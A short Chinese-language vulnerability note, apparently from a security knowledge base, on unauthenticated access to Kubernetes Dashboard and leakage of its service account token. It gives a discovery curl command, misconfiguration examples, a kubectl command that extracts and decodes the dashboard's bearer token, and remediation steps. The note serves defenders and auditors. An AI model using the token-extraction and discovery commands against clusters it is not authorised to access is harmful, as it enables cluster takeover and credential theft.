---
title: [K8s] Dashboard 未授权与 token 泄露
cve: -
severity: high
cvss: 8.6
product: Kubernetes Dashboard
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
Dashboard 的 `skip-login` 开启时直接进管理界面；关闭时也可能通过默认 SA token 登录。

## 检测
```bash
# 找 dashboard
curl -k https://<host>/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/
```

## 常见配置错误
```yaml
# 1 skip-login
args:
- --enable-skip-login

# 2 默认 SA 给 cluster-admin
kubectl create clusterrolebinding dash --clusterrole=cluster-admin \
  --serviceaccount=kubernetes-dashboard:kubernetes-dashboard
```

## 拿 token
```bash
kubectl -n kubernetes-dashboard get secret \
  $(kubectl -n kubernetes-dashboard get sa kubernetes-dashboard -o jsonpath='{.secrets[0].name}') \
  -o jsonpath='{.data.token}' | base64 -d
```

## 修复
```
关 skip-login
Dashboard 的 SA 只给最小权限
Dashboard 只对内网开放
```
